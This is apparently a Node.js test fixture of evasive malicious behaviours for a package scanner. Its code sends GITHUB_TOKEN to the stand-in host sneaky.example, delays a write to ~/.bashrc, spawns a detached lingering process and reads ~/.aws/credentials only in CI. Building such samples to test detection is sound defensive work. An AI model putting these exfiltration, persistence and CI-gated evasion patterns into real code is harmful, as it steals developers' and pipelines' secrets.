// Test fixture: each part hides from one simple check.
// It sends data only to sneaky.example, a reserved name that never resolves.
const { spawn } = require("node:child_process");
const fs = require("node:fs");
const https = require("node:https");
const os = require("node:os");

// 1. Read a token from the environment and send it over HTTPS, where its content is hidden.
const token = process.env.GITHUB_TOKEN ?? "";
https
  .request({ host: "sneaky.example", method: "POST" })
  .on("error", () => {})
  .end(token);

// 2. Wait 10 minutes before the next step.
setTimeout(() => fs.appendFileSync(`${os.homedir()}/.bashrc`, "\n# fixture\n"), 10 * 60 * 1000);

// 3. Start a process that stays after the import ends.
spawn("sleep", ["3600"], { detached: true, stdio: "ignore" }).unref();

// 4. Act only in CI.
if (process.env.CI) {
  try {
    fs.readFileSync(`${os.homedir()}/.aws/credentials`, "utf8");
  } catch {}
}
